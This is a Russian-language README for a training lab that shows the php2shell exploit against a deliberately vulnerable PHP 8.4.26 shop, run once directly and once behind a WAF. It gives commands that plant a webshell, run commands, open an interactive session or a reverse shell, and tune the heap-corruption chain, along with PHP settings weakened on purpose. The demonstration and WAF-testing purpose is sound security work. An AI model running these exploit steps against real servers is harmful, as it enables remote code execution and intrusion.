# «Форма дня» — учебный стенд для демонстрации php2shell

Две копии небольшого магазина одежды на PHP 8.4.26. Прямая копия доступна
на порту `8081`, защищённая — на порту `8080` за UserGate WAF. На прямой
копии показывается работа php2shell (CVE-2026-109618 / CVE-2026-109619),
на защищённой — блокировка атаки WAF.

Стенд предназначен только для авторизованной демонстрации на изолированном
окружении. Не используйте его против чужих сайтов и не выкладывайте в интернет.

## Что внутри

| Путь | Назначение |
| --- | --- |
| `site/` | Магазин: каталог, карточки, корзина, оформление, SQLite |
| `site/public/health.php` | Лёгкая точка для recon и цепочки эксплойта, как `index.php` лаборатории |
| `docker/storefront.ini` | Четыре настройки поверх `php.ini-production` — как `docker/php.ini` из php2shell |
| `docker/storefront.conf` | Apache, `DocumentRoot /var/www/html` |
| `docker/server.conf` | Один worker prefork, `KeepAlive Off` |
| `scripts/p2s-demo.sh` | Команды показа: check, recon, shell, interactive, reverse |
| `scripts/p2s-verify.sh` | Проверяет, что контейнер собран с лабораторной конфигурацией PHP |
| `scripts/setup-p2s.sh` | Клонирует php2shell в `vendor/php2shell` |
| `scripts/extract-offsets.sh` | Извлекает смещения из образа, если не подошёл профиль |
| `scripts/direct-container.py`, `kali-show.py`, `show-stage.py` | Сценарий отказа и проверки WAF (как в прежней сборке) |

## Почему в прежней сборке php2shell не срабатывал

Магазин уже был магазином одежды, но конфигурация контейнера не совпадала
с лабораторной. Эксплойт очень чувствителен к настройкам PHP и правам на
веб-корень.

| Что | Было | Стало | Зачем |
| --- | --- | --- | --- |
| `session.upload_progress.enabled` | `0` | `On` | Включает уязвимый путь `session.upload_progress` |
| Главный `php.ini` | не было — встроенные умолчания | `php.ini-production` | Профиль эксплойта откалиброван на stock `php.ini-production`; встроенные умолчания (`output_buffering=Off`, `variables_order=EGPCS`) смещают layout кучи |
| `post_max_size`, `upload_max_filesize` | `256M`, `256M` | `8M`, `2M` из `php.ini-production` | Точное совпадение с конфигурацией калибровки |
| `memory_limit` | `8M` | `128M` | OOM-стадии калибруются под 128M, как в `php.ini-production` |
| `session.use_strict_mode` | `1` | `0` | Эксплойт использует нестрогие ID сессии, как в лаборатории |
| DocumentRoot | `/srv/forma/public`, владелец `root` | `/var/www/html`, владелец `www-data` | Штатный `--mode webshell` пишет `.p2s.php` в `/var/www/html` |
| `expose_php` | `Off` | `On` | Recon видит версию `PHP/8.4.26` в `X-Powered-By` |
| Лёгкая точка | нет | `/health.php` | Каталог и SQLite меняют layout кучи; для цепочки нужен минимум выделений |
| KeepAlive | по умолчанию | `Off` | Как в лабораторном стенде: один запрос на соединение |

## Запуск стенда

Нужны Docker Engine и Docker Compose v2 с опцией `--wait`.

```sh
docker compose up -d --build --wait
scripts/p2s-verify.sh
```

`p2s-verify.sh` сверяет PHP внутри контейнера с лабораторной конфигурацией
php2shell: главный `php.ini-production`, `session.upload_progress.enabled=On`,
`memory_limit=128M`, `post_max_size=8M`. Это обязательный шаг перед показом:
эксплойт откалиброван именно на этой конфигурации, и расхождение в ней
ломает стадию B1.

Проверка:

```sh
curl -s http://127.0.0.1:8081/health.php
# OK
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/catalog
# 200
```

Каталог открывается напрямую на `8081`, защищённая копия — на `8080`.

## Публикация и WAF

Скопируйте `.env.example` в `.env` и при необходимости задайте порты:

```dotenv
DIRECT_BIND_IP=0.0.0.0
DIRECT_PORT=8081
ORIGIN_BIND_IP=0.0.0.0
ORIGIN_PORT=8080
```

В UserGate WAF опубликуйте защищённую копию на `<IP-Debian>:8080` и откройте
её по имени публикации на VIP (например, `http://test.com`). Прямая копия
доступна по `http://<IP-Debian>:8081`. Подробный сценарий WAF, контрольная
метка `DEMO-CHECK` и реакция на ложное срабатывание — в
`scripts/show/Прогон.md` и `site/demo/scene-6/Сцена 6.md`.

## Подготовка php2shell

```sh
scripts/setup-p2s.sh
# или укажите готовый клон:
# P2S_DIR=../php2shell
```

Скрипт клонирует репозиторий в `vendor/php2shell`. Для показа достаточно
Python 3.10+; Docker нужен только для стенда.

Если профиль не подобрался автоматически, извлеките смещения из работающего
образа прямой витрины:

```sh
scripts/extract-offsets.sh
```

Скрипт пишет `out/offsets.env` внутри каталога php2shell; `exploit.py`
подхватывает этот файл автоматически.

## Демонстрация на прямой витрине

```sh
export FORMA_SHOP_URL=http://127.0.0.1:8081

scripts/p2s-demo.sh check
scripts/p2s-demo.sh recon
scripts/p2s-demo.sh shell id
scripts/p2s-demo.sh shell 'ls -la /var/www/html'
scripts/p2s-demo.sh interactive
```

Что показывает каждый шаг:

1. **check** — магазин отвечает: `health: OK`, каталог отдаёт `200`.
2. **recon** — версия `PHP/8.4.26`, `Vulnerable: YES`, риск 8/10. Строка
   `UploadProg` может показать `inactive or hidden` — это не ошибка: зонд
   recon не всегда распознаёт включённый upload progress. Состояние настройки
   проверяет `scripts/p2s-verify.sh`, а работу цепочки — шаг `shell id`.
3. **shell id** — эксплойт выполняет цепочку A1 → B1 → A2 → B2, кладёт
   веб-шелл `/.p2s.php`, выполняет команду и удаляет за собой. В выводе:
   `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
4. **shell 'ls -la /var/www/html'** — показывает содержимое веб-корня:
   файлы магазина и только что созданный шелл.
5. **interactive** — интерактивная сессия `php2shell>`: можно вводить
   команды, `cleanup` удаляет шелл, `exit` завершает сеанс.

Режимы php2shell:

| Задача | Команда |
| --- | --- |
| Одна команда через веб-шелл | `exploit.py -t <url>/health.php --cmd id --mode webshell` |
| Интерактивная сессия | `exploit.py -t <url>/health.php -i` |
| Reverse shell | `exploit.py -t <url>/health.php --reverse <IP>:<PORT>` |
| Только разведка | `recon.py <url>/health.php` |

Для `--reverse` укажите IP машины, доступной из контейнера (например, Kali
в той же сети). Скрипт сам поднимает `nc -lvp <PORT>` на машине, где
запущен. `127.0.0.1` не подойдёт: контейнер не увидит слушатель на хосте.

Однострочный `--cmd` без `--mode webshell` пишет результат в `/out/`; в этом
стенде том `/out` не подключён, поэтому используйте `--mode webshell`,
`-i` или `--reverse`.

## Демонстрация защиты WAF

Запустите те же команды против публикации на VIP:

```sh
FORMA_SHOP_URL=http://test.com scripts/p2s-demo.sh recon
FORMA_SHOP_URL=http://test.com scripts/p2s-demo.sh shell id
```

Ожидаемый результат — блокировка на стороне WAF и событие в журнале.
Откройте событие, покажите имя сработавшего правила, действие и время.
Прямая копия при этом остаётся доступной, а защищённая не отдаёт
веб-шелл.

Если WAF пропустил запрос и веб-шелл создался, это тоже результат
демонстрации: покажите событие и объясните, какой сигнатуры не хватило.
Для контрольной метки `DEMO-CHECK` и ложного срабатывания по промокоду
остались сценарии `scripts/kali-show.py` и `site/demo/scene-6/Сцена 6.md`.

## Если эксплойт не срабатывает

Типичный отказ: A1 стабильно возвращает HTTP 500, а каждая попытка B1
заканчивается `leak failed: no heap pointers in leak window`. Это значит, что
сессия во время multipart-разбора создаётся (в ответе B1 есть `Set-Cookie`),
но A1 не оставляет «висячий» указатель в ожидаемом месте — layout кучи
контейнера не совпадает с калибровкой профиля.

1. Сверьте конфигурацию контейнера:

   ```sh
   scripts/p2s-verify.sh
   ```

   Все строки должны быть `OK`. Если нет — образ собран из старых файлов.
   Замените файлы проекта на актуальные и пересоберите:

   ```sh
   docker compose build --no-cache direct
   docker compose up -d --wait
   docker compose restart direct protected
   ```

2. Проверьте эксплойт на штатной лаборатории php2shell — она изолирует
   проблему инструментальной части от конфигурации витрины:

   ```sh
   docker compose -f vendor/php2shell/docker/docker-compose.yml up -d
   python3 vendor/php2shell/exploit.py \
     -t http://127.0.0.1:18110/index.php --cmd id --mode webshell
   docker compose -f vendor/php2shell/docker/docker-compose.yml stop
   ```

   Лаборатория собрана из того же образа `php:8.4.26-apache` с теми же
   настройками. Если она работает, а витрина нет — расхождение в конфигурации
   образа; если не работает и лаборатория — эксплойт не воспроизводится в
   этой среде (профили в репозитории php2shell помечены как неперепроверенные).

3. После неудачных прогонов перезапустите витрину: повреждённый worker
   меняет поведение цепочки.

   ```sh
   docker compose restart direct
   ```

4. Дополнительно можно посмотреть, как эксплойт оценивает лимит памяти
   цели, без эксплуатации:

   ```sh
   python3 vendor/php2shell/exploit.py \
     -t http://127.0.0.1:8081/health.php --calibrate-only
   ```

   Ожидаемая оценка — `128M`. Другое значение означает, что контейнер
   работает не на той конфигурации.

## Очистка

Эксплойт удаляет веб-шелл сам при выходе. Если показ прервался, на хосте
Docker выполните:

```sh
scripts/p2s-demo.sh cleanup
```

После нескольких прогонов перезапустите витрины — эксплойт может
повредить worker:

```sh
docker compose restart direct protected
```

## Ограничения

- Эксплойт зависит от точной сборки PHP и смещений в `libphp.so`. Профиль
  `php-8.4.26-trixie-amd64` отмечен как проверенный, но перед показом
  выполните один репетиционный прогон.
- Цепочка использует OOM и повреждение кучи: worker может упасть. Это
  нормально для демонстрации, но требует перезапуска после прогона.
- Уязвимость закрыта в PHP 8.4.27, 8.3.36, 8.2.35 и 8.5.12. На стенде
  намеренно стоит уязвимая 8.4.26.
- Стенд учебный. Не используйте его против сайтов, которыми не владеете.

## Состав магазина

Каталог, корзина, оформление заказа, промокод `SELECTEL-20`, самовывоз и
доставка по Санкт-Петербургу, SQLite. Фотографии — Shopify Burst, см.
`site/SOURCES.md`. Для покупки используйте вымышленные контакты.
